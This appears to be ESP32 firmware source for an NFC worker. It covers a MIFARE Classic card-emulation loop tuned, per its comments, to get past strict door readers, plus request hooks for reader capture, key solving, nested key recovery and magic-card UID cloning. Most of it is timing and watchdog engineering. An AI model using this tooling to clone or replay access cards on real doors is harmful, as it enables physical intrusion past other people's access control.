 * vTaskDelay(1) from this prio-19 worker does NOT guarantee that core 1's IDLE task runs: the freed tick goes
 * to the highest READY task on the core, which is taskLVGL (prio 4, pinned to core 1) whenever it has work.
 * While a reader keeps us busy the worker leaves LVGL ~1 ms per 40 ms, so a redraw backlog (the Emulating
 * counters change every exchange; a bridge "launch" is drained on that same task) never clears, LVGL is
 * ready at EVERY yield, and IDLE1 starves into the 8 s task-WDT despite the yields. emu_feed_idle() sleeps
 * min_ticks, then keeps sleeping a tick at a time until a core-local idle hook confirms IDLE actually ran
 * (that same idle pass runs the task-WDT's own idle hook), capped at EMU_IDLE_FEED_MAX_MS. On a quiet core
 * that is exactly min_ticks, so behaviour is unchanged; it only stretches while LVGL is backlogged, and it
 * is only called where no reply is owed (between exchanges / after a reader has been silent 40 ms). */
#define EMU_IDLE_FEED_MAX_MS 50
static volatile uint32_t s_emu_idle_runs;   /* bumped by the worker core's IDLE task on every idle pass */
static bool              s_emu_idle_hooked;
static bool emu_idle_hook(void)
{
    s_emu_idle_runs++;
    return true;   /* true = the core may still waiti as usual */
}
static void emu_idle_hook_ensure(void)
{
    if (s_emu_idle_hooked) { return; }
    /* Registered for the CALLING core: the worker is pinned to core 1, so this hooks IDLE1. */
    s_emu_idle_hooked = (esp_register_freertos_idle_hook_for_cpu(emu_idle_hook, xPortGetCoreID()) == ESP_OK);
    if (!s_emu_idle_hooked) {
        ESP_LOGW(TAG, "  emu: idle hook unavailable — emulation yields fall back to plain tick sleeps");
    }
}
static void emu_feed_idle(TickType_t min_ticks)
{
    const uint32_t   seen = s_emu_idle_runs;
    const TickType_t t0   = xTaskGetTickCount();
    vTaskDelay(min_ticks > 0 ? min_ticks : 1);
    if (!s_emu_idle_hooked) { return; }
    while (s_emu_idle_runs == seen &&
           (TickType_t)(xTaskGetTickCount() - t0) < pdMS_TO_TICKS(EMU_IDLE_FEED_MAX_MS)) {
        vTaskDelay(1);
    }
}

/* ---- W5-Q: quiesce the rest of the system for a card-emulation session ------------------------------
 * The FDT-critical reply path (serveClassicEmu) is the SAME code the stripped `nocsif-sylvan` build runs
 * to open the door; on the loaded daily firmware it misses the ~86 us grid for reasons sylvan does not
 * have — Wi-Fi/BLE coexistence arbitration + their ISR / cache / memory-bus churn on core 0, and the
 * SX1262 survey contending on the shared SPI3. So recreate sylvan's quiet room ON DEMAND: suspend those
 * contenders at session start and restore EXACTLY what was running at the end, so the daily firmware is
 * unchanged after a tap. Every call here only enqueues a command to the owning worker (non-blocking, no
 * radio / stack / flash / lock touch on THIS task), so all are safe from the prio-19 NFC worker. The
 * same-core taskLVGL is already handled by the prio-19 raise + emu_feed_idle, so it is left alone. */
static bool s_q_applied;
static bool s_q_wifi_on;
static bool s_q_ble_bg_held;
static bool s_q_lora_survey, s_q_lora_listen, s_q_lora_activity;

static void emu_quiesce(bool on)
{
    if (on) {
        if (s_q_applied) { return; }
        s_q_applied = true;

        /* Wi-Fi: the biggest core-0 load + the Wi-Fi/BLE coex arbitration. Snapshot intent so a user who
         * had it off stays off, and one who had it on gets it back (async reconnect) at session end. */
        s_q_wifi_on = nocsif_wifi_enabled();
        if (s_q_wifi_on) { nocsif_wifi_request_enable(false); }

        /* BLE: pause the background watcher scan (the heavy, cache-churning part). The phone link and the
         * controller stay up (never torn down); bg_hold has a clean symmetric resume. */
        s_q_ble_bg_held = nocsif_ble_bg_held();
        if (!s_q_ble_bg_held) { nocsif_ble_bg_hold(true); }

        /* LoRa: the SX1262 shares SPI3 with the ST25R3916 — a survey/listen/scan burst mid-FDT-window is
         * fatal. Idle, its worker blocks on its queue (no SPI3). Snapshot + stop only what was running. */
        s_q_lora_survey   = nocsif_lora_surveying();
        s_q_lora_listen   = nocsif_lora_listening();
        s_q_lora_activity = nocsif_lora_activity_scanning();
        if (s_q_lora_survey)   { nocsif_lora_set_survey(false); }
        if (s_q_lora_listen)   { nocsif_lora_set_listen(false); }
        if (s_q_lora_activity) { nocsif_lora_set_activity(false); }

        ESP_LOGW(TAG, "  emu quiesce ON (wifi=%d ble_bg_held=%d lora s/l/a=%d/%d/%d) — restored at stop",
                 s_q_wifi_on, s_q_ble_bg_held, s_q_lora_survey, s_q_lora_listen, s_q_lora_activity);
    } else {
        if (!s_q_applied) { return; }
        s_q_applied = false;

        if (s_q_wifi_on)        { nocsif_wifi_request_enable(true); }
        if (!s_q_ble_bg_held)   { nocsif_ble_bg_hold(false); }
        if (s_q_lora_survey)    { nocsif_lora_set_survey(true); }
        if (s_q_lora_listen)    { nocsif_lora_set_listen(true); }
        if (s_q_lora_activity)  { nocsif_lora_set_activity(true); }

        ESP_LOGW(TAG, "  emu quiesce OFF — system restored");
    }
}

/* Continuous emulation loop (runs while s_emu_on, like scan_loop / probe_loop). Arms NFC-A listen in
 * bounded windows so the shared SPI3 / SD bus is released between reader taps and Stop stays responsive;
 * an active reader exchange is served to completion within its window. Drops the field + re-inits the
 * poller on exit so the next normal Read starts clean. */
static void emu_loop(void)
{
    if (!nocsif_sdcard_lock(1500)) {
        s_emu_state = (int)NOCSIF_NFC_EMU_ERROR;
        s_emu.active = false;
        s_emu_on = false;
        return;
    }
    if (!s_brought_up) { bring_up(); }
    nocsif_sdcard_unlock();
    if (!s_brought_up || s_reader == NULL || s_nfc == NULL) {
        s_emu_state = (int)NOCSIF_NFC_EMU_ERROR;
        s_emu.active = false;
        s_emu_on = false;
        return;
    }

    RfalRfST25R3916Class *r = s_reader;

    /* W5-E1: arm the hardware edge ISR for this session, and measure the listen-path timing margin
     * once under the ambient load the Emulating screen runs in (Wi-Fi/BLE live, PSRAM in use, SPI3
     * contended) before we start presenting. Logs + caches an honest verdict vs the 86.4 us / ±400 ns
     * ISO 14443-3A FDT grid for E2. The probe needs the bus; hold the lock across it only. */
    s_irq_edge_count = 0;
    s_irq_edge_us    = 0;
    nfc_irq_install();
    /* Run the heavy FDT-timing probe ONCE per boot, not on every emu_loop entry. It characterises the
     * platform's FIXED timing floor (CPU clock, IRQ-dispatch jitter, SPI3 op cost) — which does not
     * change between reader sessions — so once per boot is enough (cached in s_timing for the UI).
     * NOTE: the Emulate -> Stop -> Emulate task-WDT was NOT caused by re-running this probe (gating it did
     * not fix it). Root cause: its bare-metal section disabled SPI3's trans-done interrupt and released
     * the bus without re-enabling it, so the next SD block read (the saved-dump reload on re-enter) hung
     * taskLVGL forever. Fixed by the spi_ll_enable_int() hand-back in nfc_timing_probe/exitFastMode(). */
    static bool s_timing_probed = false;
    if (!s_timing_probed) {
        nfc_timing_probe(r);   /* takes the SD/SPI3 lock itself, only around its bus section */
        s_timing_probed = true;
    }

    rfalLmConfPA confA;
    memset(&confA, 0, sizeof confA);
    confA.nfcidLen = (s_emu_uid_len >= 10) ? RFAL_LM_NFCID_LEN_10
                   : (s_emu_uid_len >= 7)  ? RFAL_LM_NFCID_LEN_07
                                           : RFAL_LM_NFCID_LEN_04;
    memcpy(confA.nfcid, s_emu_uid, (s_emu_uid_len > 10U) ? 10U : s_emu_uid_len);
    confA.SENS_RES[0] = s_emu_atqa[0];
    confA.SENS_RES[1] = s_emu_atqa[1];
    confA.SEL_RES     = s_emu_sak;

    s_emu_state = (int)NOCSIF_NFC_EMU_LISTENING;
    publish_status("emu");
    publish_readout("Emulating card \xC2\xB7 present to a reader\xE2\x80\xA6");
    ESP_LOGW(TAG, "==== NFC CARD EMULATION (listen NFC-A) UID %02X%02X%02X%02X.. ATQA %02X%02X SAK %02X mode=%d ====",
             s_emu_uid[0], s_emu_uid[1], s_emu_uid[2], s_emu_uid[3],
             s_emu_atqa[0], s_emu_atqa[1], s_emu_sak, s_emu_mode);

    uint8_t  rxBuf[64];
    uint16_t rxLenBits = 0;
    uint32_t lastState = 0xFFFFFFFFU;
    bool     listenFailed = false;
    bool     regsLogged = false;   /* range diag: one register snapshot per session, right after listen arms */
    uint8_t  maxLmState = 0;   /* W5-E2b diag: highest rfalLmState reached across the session — pinpoints
                                * where selection stalls. 0x02 IDLE (field only) < 0x03 READY_A (watch
                                * answered REQA, in anticollision) < 0x06 ACTIVE_A (reader SELECTed us). */

    /* W5-E2b: run the emulation session at an elevated priority on the (WiFi/BLE-free) core 1 the
     * worker is pinned to, so the FDT-critical reply path isn't preempted mid-exchange. Restored on
     * exit. 19 sits below the WiFi/BT/timer system tasks (which are on core 0 anyway) and above the
     * app task pile, so on core 1 the responder runs essentially unopposed during a reader tap. */
    UBaseType_t s_prio_saved = uxTaskPriorityGet(NULL);
    emu_idle_hook_ensure();   /* before the prio raise: the yields below must be able to confirm IDLE1 ran */
    vTaskPrioritySet(NULL, 19);

    /* W5-Q — recreate the stripped build's quiet room: suspend Wi-Fi / BLE bg scan / LoRa for the whole
     * session so the FDT-critical reply isn't knocked past the 86 us grid by coexistence + bus churn.
     * Snapshotted inside; restored right after the priority is dropped on exit (every path flows there). */
    emu_quiesce(true);

    /* W5-F — pick the Classic {at} reply path for this session, off the FDT-critical path. Mode 1 creates
     * the RMT load-mod channel (idempotent; on GPIO MOSI, pad handed straight back to SPI) so the Flipper
     * transparent-mode waveform is ready; if it can't be brought up the driver stays on the FIFO reply. */
    if (s_emu_mode == (int)NOCSIF_NFC_EMU_MODE_CLASSIC) {
        r->rfalMf1EmuSetAtMode(s_emu_at_mode, NFC_PIN_MOSI, NFC_PIN_SCK);
        /* W5-F: force the bare-metal READ-reply stream (not rmt_transmit) — the long-reply path the
         * field-proven sylvan build used to open doors (SYLVAN_LONG_REPLY_AB 0). rmt_transmit reads fine
         * on a lenient PM3 but is the path that drew ZERO engagement at strict doors (sylvan finding). */
        nocsif_iso14443a_rmt_set_stream_transmit(false);
    }

    while (s_emu_on) {
        if (!nocsif_sdcard_lock(1000)) { vTaskDelay(pdMS_TO_TICKS(60)); continue; }

        r->rfalFieldOff();   /* listen mode is passive — do not energize the field */
        nfc_listen_efd_auto(r);   /* field detector on, or listen never sees the reader */
        /* W5-F/depth: (re-)pin max load-mod depth each listen arm (the listen (re)init resets PT_MOD) —
         * matches the sylvan door build; crosses the strict-reader engage threshold. Analog-only, off the
         * FDT-critical path (we are still waiting for the reader's first frame here). */
        r->st25r3916ChangeRegisterBits(ST25R3916_REG_PT_MOD, ST25R3916_REG_PT_MOD_ptm_res_mask,
                                       (uint8_t)(NOCSIF_EMU_PTM_RES << ST25R3916_REG_PT_MOD_ptm_res_shift));
        ReturnCode ls = r->rfalListenStart(RFAL_LM_MASK_NFCA, &confA, NULL, NULL,
                                           rxBuf, (uint16_t)(sizeof rxBuf * 8U), &rxLenBits);
        if (ls != ERR_NONE) {
            nocsif_sdcard_unlock();
            ESP_LOGW(TAG, "  rfalListenStart failed (%d) — listen/card-emulation unavailable here", (int)ls);
            listenFailed = true;
            break;
        }
        r->rfalSetFDTListen(1172);   /* ~86 us ISO14443A PICC FDT grid for the application reply */
        if (!regsLogged) {
            regsLogged = true;
            nfc_log_regs(r, "emu-listen");   /* receiver gain / thresholds / PT_MOD as the reader will meet them */
        }

        /* W5-E2b: fast mode (bus held + bare-metal GPSPI3, ~6 us/op) is entered ONLY once the reader has
         * SELECTED us (ACTIVE_A), NOT across the whole window. Anticollision/selection is driven by RFAL's
         * listen worker over MANY small register ops whose correctness — not speed — is what matters; that
         * path is proven on the normal spi_master transport (the live-reader test reached ACTIVE_A ~45x),
         * so we leave it untouched. Entering fast mode at selection still arms the fast path BEFORE the
         * CRYPTO1 AUTH frame (which is the only FDT-critical exchange), with its ~90 us acquire/warm-up
         * paid during the reader's select->auth gap, not inside the 86.4 us reply budget. */
        uint32_t winStart = xTaskGetTickCount();
        bool     served   = false;
        uint32_t lastFed  = winStart;   /* last tick the core-1 idle task was fed (selected-spin WDT guard below) */
        while (s_emu_on && (int32_t)(xTaskGetTickCount() - winStart) < (int32_t)pdMS_TO_TICKS(600)) {
            r->rfalRunListenModeWorker();

            bool dataFlag = false;
            rfalLmState st = r->rfalListenGetState(&dataFlag, NULL);
            if ((uint8_t)st > maxLmState && (uint8_t)st != 0xFF) { maxLmState = (uint8_t)st; }
            bool selected = (st == RFAL_LM_STATE_ACTIVE_A || st == RFAL_LM_STATE_ACTIVE_Ax);
            if ((uint32_t)st != lastState) {
                if (selected) {
                    s_emu.selections++;
                    s_emu_state = (int)NOCSIF_NFC_EMU_SELECTED;
                    /* W5-E2b: selected — arm the bare-metal fast path NOW (before the CRYPTO1 AUTH), so the
                     * acquire + warm-up happen in the reader's select->auth gap, not in the reply budget.
                     * enterFastMode() is a no-op if already fast (reader re-selecting within this window). */
                    s_spi.enterFastMode(NFC_PIN_CS);
                    /* W5-E4: arm the fixed-nonce fast reply in this same select->AUTH gap. The listen
                     * worker then fires the cleartext nonce the instant it reads the AUTH frame — before
                     * the ~87us dispatch + ~44us crypto — so it beats the ~86.4us FDT grid at a real door
                     * (where the transceiveBits path measured resp_min 138us, served=0). Classic emu only;
                     * every other path leaves the arm clear, so the worker fire is a no-op for them. */
#if NOCSIF_EMU_PREFIRE_NONCE
                    if (s_emu_mode == (int)NOCSIF_NFC_EMU_MODE_CLASSIC && s_mf1 != NULL) {
                        s_mf1->emuArmFastNonce();
                    }
#endif
                }
                lastState = (uint32_t)st;
            }

            if (dataFlag) {
                /* W5-E1: prefer the true hardware-edge time the GPIO5 ISR recorded for the frame's
                 * RX-end IRQ (resolves the firmware turnaround from the actual RF event, not from
                 * this poll). Fall back to now if the edge was never seen (ISR disabled). Only trust
                 * an edge newer than this listen window (guards a stale pre-session edge). */
                int64_t t_now  = esp_timer_get_time();
                int64_t t_edge = s_irq_edge_us;
                int64_t t_first = (t_edge > 0 && (t_now - t_edge) < 50000) ? t_edge : t_now;
                emu_serve_session(r, rxBuf, rxLenBits, t_first);
                served = true;
                break;   /* exchange done — stop + re-arm for the next reader tap */
            }
            /* W5-E2b: once the reader has selected us, the CRYPTO1 AUTH is imminent and its reply must
             * land in the 86.4 us grid — a 2 ms poll tick would miss it, so tight-spin (the fast-path
             * worker pass is ~us) until the frame arrives or the window ends. While merely waiting for
             * a tap (not selected) keep the cooperative 2 ms sleep so Stop stays responsive + the core
             * breathes. */
            if (!selected) {
                vTaskDelay(pdMS_TO_TICKS(2));
                lastFed = xTaskGetTickCount();
            } else if ((int32_t)(xTaskGetTickCount() - lastFed) >= (int32_t)pdMS_TO_TICKS(40)) {
                /* Idle-task-WDT guard. This is the one core-1 spin that intentionally does not yield while
                 * ACTIVE_A, so the FDT-critical CRYPTO1 reply is never preempted. A real reader begins its
                 * select->AUTH exchange within ~1-2 ms of selecting us; 40 ms of silence means it is parked
                 * on us (or walked off mid-select) with NO frame pending — and a reply is only ever owed in
                 * response to a received frame (dataFlag), so feeding the idle task one tick here cannot miss
                 * one. The worker is pinned to core 1 and is NOT task-WDT-subscribed (see nocsif_nfc_init), so
                 * without this a reader that holds us in ACTIVE_A could starve IDLE1 into the 8 s task-WDT
                 * (the documented idle-WDT backstop then reboots + records it). 40 ms is >20x any live
                 * select->reply gap, so this never fires inside an exchange — the FDT reply path is untouched.
                 * emu_feed_idle, not vTaskDelay(1): a bare tick goes to a backlogged taskLVGL, not IDLE1. */
                emu_feed_idle(1);
                lastFed = xTaskGetTickCount();
            }
        }

        s_spi.exitFastMode();   /* hand SPI3 back to spi_master so SD + LoRa work again */
        r->rfalListenStop();
        nocsif_sdcard_unlock();

        if (!served && s_emu_state == (int)NOCSIF_NFC_EMU_SELECTED) {
            s_emu_state = (int)NOCSIF_NFC_EMU_LISTENING;   /* reader walked away */
        }
        if (!served) {
            emu_feed_idle(pdMS_TO_TICKS(20));              /* breathe (IDLE1-confirmed); keep Stop responsive */
        } else {
            /* IDLE1-WDT fix: a served exchange previously skipped this yield entirely. A reader that floods
             * frames faster than the 40 ms selected-spin guard (back-to-back select->AUTH, or nested AUTH/READ
             * runs that keep serveClassicEmu fed toward its 400 ms bound) therefore re-armed the window with NO
             * yield between exchanges — neither the 40 ms guard (never idle 40 ms, a frame always arrived first)
             * nor the 20 ms breathe (served) fired — and starved IDLE1 into the 8 s task-WDT (observed on the
             * E2d Classic-emulation bench with a Flipper parked in crack mode). Feed the idle task one tick
             * after every served exchange: the reply is already on-air (served => we are between exchanges, not
             * inside the FDT reply grid), so this cannot miss a reply, and it caps the no-IDLE1 span at one
             * serveClassicEmu bound (<= 400 ms) << 8 s. emu_feed_idle confirms IDLE1 actually ran — a bare
             * vTaskDelay(1) hands the tick to taskLVGL whenever it is backlogged. */
            emu_feed_idle(1);
        }
    }

    vTaskPrioritySet(NULL, s_prio_saved);   /* W5-E2b: restore the worker's normal priority */
    emu_quiesce(false);                     /* W5-Q: restore Wi-Fi / BLE bg scan / LoRa to the pre-session state */

    /* W5-E4: disarm the fixed-nonce fast reply so no later listen use (nor the next re-init) can fire it. */
    if (s_mf1 != NULL) { s_mf1->emuDisarmFastNonce(); }

    /* W5-E1: tear down the hardware edge ISR (leaves the shared GPIO ISR service installed). */
    nfc_irq_uninstall();

    /* Listen bypassed the high-level poller; drop the field + re-init so the next Read starts clean. */
    if (nocsif_sdcard_lock(1000)) {
        r->rfalFieldOff();
        /* LTE Mode is short of internal RAM, and its 3G search wants it: the reply's frame (3.6 KB) goes back. */
        if (nocsif_ltemode_active()) { nocsif_iso14443a_rmt_rest(); }
        s_nfc->rfalNfcInitialize();
        nocsif_sdcard_unlock();
    }

    s_emu.active = false;
    if (listenFailed) {
        s_emu_state = (int)NOCSIF_NFC_EMU_ERROR;
        snprintf(s_emu.message, sizeof s_emu.message, "Card emulation unavailable on this unit.");
        publish_status("err");
        publish_readout("Emulation: listen-mode start failed.");
    } else {
        s_emu_state = (int)NOCSIF_NFC_EMU_IDLE;
        publish_status("tap");
        publish_readout("Tap Read Tag to scan for a tag.");
    }
    ESP_LOGW(TAG, "  emulation stopped: selections=%d frames=%d served=%d auth=%d nrar=%d resp_min=%u us "
                  "nt[disp=%u crypto=%u build=%u] in_time=%d edges=%u maxLmState=0x%02X",
             s_emu.selections, s_emu.frames, s_emu.reads_served, s_emu.auth_seen, s_emu.reached_nrar,
             s_emu.resp_latency_us, s_emu.nt_dispatch_us, s_emu.nt_crypto_us, s_emu.nt_build_us,
             (int)s_emu.responded_in_time, (unsigned)s_irq_edge_count, maxLmState);
    /* W5-E5 — wall #2 ({at}) line: at_real = the TRUE {nr}{ar}->{at}-on-air turnaround vs the 86.4 us FDT;
     * at_real = dispatch + compute(cipher) + arm. follow>0 means a real door accepted {at} (wall #2 cleared). */
    ESP_LOGW(TAG, "  {at} wall#2: follow=%d at_real_min=%u us [dispatch=%u compute=%u lat(tNrAr)=%u] (need < 86.4)",
             s_emu.reached_follow, s_emu.at_real_us, s_emu.at_dispatch_us, s_emu.at_compute_us, s_emu.at_lat_us);
    ESP_LOGW(TAG, "  (maxLmState: 0x02=IDLE field-only  0x03=READY_A answered REQA, in anticollision  "
                  "0x06=ACTIVE_A reader selected us)");

    /* W5-E3: latch this finished session for bridge readback (`emustat`), so a door tap taken while
     * unplugged can be fetched after reconnect — unaffected by the next re-arm or heartbeat log churn. */
    s_emu.max_lm_state = maxLmState;
    s_emu_last = s_emu;
}

static void nfc_task(void *arg)
{
    (void)arg;
    volatile uint8_t probe;                          /* used only to check where this stack lives */
    ESP_LOGI(TAG, "worker up: stack in %s", esp_ptr_external_ram((void *)&probe) ? "PSRAM" : "INTERNAL");
    for (;;) {
        ulTaskNotifyTake(pdTRUE, portMAX_DELAY);   /* wait for a read / scan / probe / write request */
        if (s_probe_on)            { probe_loop(); }      /* MP live metal probe (nocsif_nfc_probe_start)     */
        else if (s_antpwr_on)      { antpwr_loop(); }     /* TL12 antenna field-power (nocsif_nfc_antpwr_start) */
        else if (s_rdrmon_on)      { rdrmon_loop(); }     /* TL8 reader-field monitor (nocsif_nfc_rdrmon_start) */
        else if (s_trace_on)       { trace_loop(); }      /* TL13 session trace -> SD (nocsif_nfc_trace_start)  */
        else if (s_trace_clear_req){ do_trace_clear(); }  /* TL13 clear trace file (nocsif_nfc_trace_clear)     */
        else if (s_scan_on)        { scan_loop(); }       /* read-flow auto-detect (nocsif_nfc_scan_start)    */
        else if (s_emu_on)         { emu_loop(); }        /* card emulation / listen mode (emulate_start)      */
        else if (s_magic_write_req){ do_magic(); }        /* WR9-WR11 magic UID write / clone / wipe          */
        else if (s_magic_probe_req){ do_magic_probe(); }  /* RD23 magic-class probe (nocsif_nfc_request_magic_probe) */
        else if (s_magic_gen3_lock_req) { do_magic_gen3_lock(); } /* gen3 permanent UID lock (caller-only)     */
        else if (s_write_req)      { do_write(); }        /* staged tag write (nocsif_nfc_write_blocks)       */
        else if (s_ndef_req)       { do_ndef(); }         /* staged NDEF compose-write (nocsif_nfc_ndef_write) */
        else                       { do_read(); }         /* one-shot read / self-test (request_read/selftest) */
    }
}

esp_err_t nocsif_nfc_init(void)
{
    if (s_task != NULL) {
        return ESP_OK;   /* already running */
    }
    /* TL6 — load the persisted key-dictionary mode + operator custom keys so the first Classic dump /
     * autopwn uses them (idempotent; RAM + NVS only, safe here on the LVGL task). Harmless in safe mode. */
    nocsif_keydict_init();
    /* Seed the published strings before any getter can run. */
    if (nocsif_reliability_safe_mode()) {
        publish_status("off");
        publish_readout("NFC disabled (safe mode).");
        ESP_LOGW(TAG, "safe mode — NFC bring-up skipped");
        return ESP_OK;   /* no worker task created; nocsif_nfc_available() stays false */
    }
    publish_status("tap");
    publish_readout("Tap Read Tag to scan for a tag.");

    /* Low priority: the RFAL poll loops busy-yield, so keep them below the UI/system tasks.
     * Not Task-WDT-subscribed, so a bounded discovery can't panic; a pathological spin is
     * still caught by the idle-task WDT (reliability A1) -> reboot + recorded. */
    /* Stack in INTERNAL RAM (static BSS buffer, NOT xTaskCreateWithCaps+SPIRAM): RFAL's register ops hand
     * small *stack* buffers and an on-stack spi_transaction_t to the DMA-enabled SPI3 driver, and a
     * PSRAM-resident stack panics that path in spi_master setup_priv_desc (observed: panic task=nfc, see
     * gotcha-nfc-worker-spi-psram-stack-panic). The old PSRAM stack dated from when this unit's NFC TX was
     * assumed dead (PLAN §4.12) and the worker was dead weight; the replacement unit's NFC works and is
     * actively used, so it now does real, repeated SPI DMA.
     * xTaskCreateStatic over the file-scope s_task_stack/s_task_tcb (see their declaration): the stack is
     * reserved at link time, so this never fails its allocation the way the old lazy xTaskCreate did once
     * the internal pool was fragmented — which left NFC dead until reboot in longer sessions. The only
     * NULL return now is a bad-parameter guard (buffers are static, so it does not happen in practice). */
    /* W5-E2b: pin the worker to CORE 1. WiFi task + BT controller + NimBLE host are all pinned to
     * core 0 (sdkconfig), so core 1 is the quiet core — running NFC here keeps the shared-SPI3 RFAL
     * ops (and especially the card-emulation FDT-critical reply path) off the core that generates the
     * 0.1-2 ms dispatch jitter the W5-E1 harness measured. All NFC work is bursty + mutex-serialised
     * (nocsif_sdcard_lock), so the fixed affinity is safe for reads/scans too. */
    s_task = xTaskCreateStaticPinnedToCore(nfc_task, "nfc", NFC_TASK_STACK_SZ, NULL, 3,
                                           s_task_stack, &s_task_tcb, 1);
    if (s_task == NULL) {
        ESP_LOGE(TAG, "failed to create nfc worker task");
        return ESP_ERR_NO_MEM;
    }
    ESP_LOGI(TAG, "nfc worker ready (static stack, core 1, lazy bring-up on first read)");
    return ESP_OK;
}

void nocsif_nfc_request_read(void)
{
    if (s_task != NULL) {
        xTaskNotifyGive(s_task);   /* wakes the worker; harmless if a scan is already running */
    }
}

void nocsif_nfc_request_selftest(void)
{
    s_test_result = NOCSIF_NFC_TEST_PENDING;   /* cleared; hw_selftest sets the verdict when it runs */
    s_selftest_req = true;         /* picked up by the worker's next scan */
    if (s_task != NULL) {
        xTaskNotifyGive(s_task);
    }
}

void nocsif_nfc_request_aat_sweep(void)
{
    s_aat_req = true;              /* consumed by the next do_read() (see hw_aat_sweep) */
    if (s_task != NULL) {
        xTaskNotifyGive(s_task);
    }
}

void nocsif_nfc_request_aat_grid(void)
{
    s_aat2_req = true;             /* consumed by the next do_read() (see hw_aat2_sweep) */
    if (s_task != NULL) {
        xTaskNotifyGive(s_task);
    }
}

void nocsif_nfc_request_reg_sweep(void)
{
    s_regsweep_req = true;         /* consumed by the next do_read() (see hw_reg_sweep) */
    if (s_task != NULL) {
        xTaskNotifyGive(s_task);
    }
}

void nocsif_nfc_request_field_meter(unsigned secs)
{
    if (secs < 3U)  { secs = 3U; }
    if (secs > 60U) { secs = 60U; }
    s_fmeter_s   = (uint16_t)secs;
    s_fmeter_req = true;           /* consumed by the next do_read() (see hw_field_meter) */
    if (s_task != NULL) {
        xTaskNotifyGive(s_task);
    }
}

bool nocsif_nfc_set_tune(int rxboost, int reg_mv, int lrx, int trg_mv, int ptm, char *msg, size_t msglen)
{
    /* NOCSIF_NFC_TUNE_KEEP (-2) = leave that override as it is. Validate everything before changing anything. */
    static const uint16_t trg_mvs[] = { 75, 105, 150, 205, 290, 400, 560, 800 };   /* trg codes 0..7 (§4.5.52) */
    int trg_code = -1;
    if (trg_mv > 0) {
        for (int i = 0; i < 8; i++) { if (trg_mvs[i] == trg_mv) { trg_code = i; } }
    }
    const char *bad = NULL;
    if (rxboost != NOCSIF_NFC_TUNE_KEEP && rxboost != 0 && rxboost != 1) {
        bad = "rxboost: 0|1";
    } else if (reg_mv != NOCSIF_NFC_TUNE_KEEP && reg_mv != 0 && (reg_mv < 3100 || reg_mv > 3400 || (reg_mv % 100) != 0)) {
        bad = "reg: 0 (auto) or 3100|3200|3300|3400 mV";
    } else if (lrx != NOCSIF_NFC_TUNE_KEEP && (lrx < 0 || lrx > 2)) {
        bad = "lrx: 0 (inherited)|1 (full gain)|2 (full gain + 5.5 dB)";
    } else if (trg_mv != NOCSIF_NFC_TUNE_KEEP && trg_mv != 0 && trg_code < 0) {
        bad = "trg: 0 (stock 105) or 75|105|150|205|290|400|560|800 mV";
    } else if (ptm != NOCSIF_NFC_TUNE_KEEP && (ptm < -1 || ptm > 15)) {
        bad = "ptm: -1 (stock 5) or 0..15";
    }
    if (bad != NULL) {
        if (msg != NULL && msglen > 0) { snprintf(msg, msglen, "%s", bad); }
        return false;
    }
    if (rxboost != NOCSIF_NFC_TUNE_KEEP) { s_tune_rxboost = (uint8_t)rxboost; }
    if (reg_mv  != NOCSIF_NFC_TUNE_KEEP) { s_tune_reg = reg_mv ? (uint8_t)(0x5 + (reg_mv - 2400) / 100) : 0U; }
    if (lrx     != NOCSIF_NFC_TUNE_KEEP) { s_tune_lrx = (uint8_t)lrx; }
    if (trg_mv  != NOCSIF_NFC_TUNE_KEEP) { s_tune_trg = trg_mv ? (uint8_t)(trg_code + 1) : 0U; }
    if (ptm     != NOCSIF_NFC_TUNE_KEEP) { s_tune_ptm = (ptm >= 0) ? (uint8_t)(ptm + 1) : 0U; }
    if (msg != NULL && msglen > 0) {
        /* reg: rege code -> mV (Table 92, 3.3 V mode: code 5 = 2400 mV, +100 mV/step); 0 = auto. */
        unsigned reg_now = s_tune_reg ? 2400U + 100U * ((unsigned)s_tune_reg - 5U) : 0U;
        unsigned trg_now = s_tune_trg ? trg_mvs[s_tune_trg - 1U] : 105U;
        int      ptm_now = s_tune_ptm ? (int)s_tune_ptm - 1 : 5;
        snprintf(msg, msglen, "rxboost=%u reg=%u%s lrx=%u trg=%u mV%s ptm=%d%s (not saved; reboot = stock)",
                 (unsigned)s_tune_rxboost, reg_now, s_tune_reg ? " mV" : " (auto)", (unsigned)s_tune_lrx,
                 trg_now, s_tune_trg ? "" : " (stock)", ptm_now, s_tune_ptm ? "" : " (stock)");
    }
    s_tune_req = true;             /* chip-level registers are written by the worker, under the SPI lock */
    if (s_task != NULL) {
        xTaskNotifyGive(s_task);
    }
    return true;
}

void nocsif_nfc_request_nested_probe(void)
{
    s_nested_req = true;          /* consumed by the next do_read() (see classic_nested_probe) */
    if (s_task != NULL) {
        xTaskNotifyGive(s_task);
    }
}

void nocsif_nfc_request_reader_capture(void)
{
    /* Reset the UI-polled result and show LISTENING at once, so the Capture Reader screen reflects
     * "starting" before the worker picks the request up. The worker fills s_cap live from there. */
    memset(&s_cap, 0, sizeof s_cap);
    memcpy(s_cap.uid, s_cap_uid, sizeof s_cap.uid);
    s_cap.auth_sector = -1;
    s_cap.window_ms   = 12000;
    s_cap_state       = (int)NOCSIF_NFC_CAP_LISTENING;
    s_solve_state     = (int)NOCSIF_NFC_SOLVE_IDLE;   /* a fresh capture invalidates any prior solved key */
    s_capture_req     = true;         /* consumed by the next do_read() (see classic_reader_capture) */
    if (s_task != NULL) {
        xTaskNotifyGive(s_task);
    }
}

void nocsif_nfc_request_solve(void)
{
    if (s_task == NULL) {                 /* safe mode: no worker */
        s_solve_state = (int)NOCSIF_NFC_SOLVE_NODATA;
        return;
    }
    s_solve_state = (int)NOCSIF_NFC_SOLVE_RUNNING;   /* UI shows "solving" before the worker picks up */
    s_solve_req   = true;                 /* consumed by the next do_read() (see classic_reader_solve) */
    xTaskNotifyGive(s_task);
}

void nocsif_nfc_request_solve_selftest(void)
{
    if (s_task == NULL) {
        s_solve_state = (int)NOCSIF_NFC_SOLVE_NONE;
        return;
    }
    s_solve_state         = (int)NOCSIF_NFC_SOLVE_RUNNING;
    s_solve_selftest_req  = true;         /* consumed by the next do_read() (see classic_reader_solve_selftest) */
    xTaskNotifyGive(s_task);
}

void nocsif_nfc_request_emulate_selftest(void)
{
    if (s_task == NULL) { return; }        /* safe mode: no worker */
    s_emu_selftest_req = true;             /* consumed by the next do_read() (pure compute, no lock) */
    xTaskNotifyGive(s_task);
}

void nocsif_nfc_request_nested_recover(void)
{
    if (s_task == NULL) {                  /* safe mode: no worker */
        s_nested_state = (int)NOCSIF_NFC_NESTED_NOCARD;
        return;
    }
    s_nested_state       = (int)NOCSIF_NFC_NESTED_RUNNING;  /* UI shows "running" before the worker picks up */
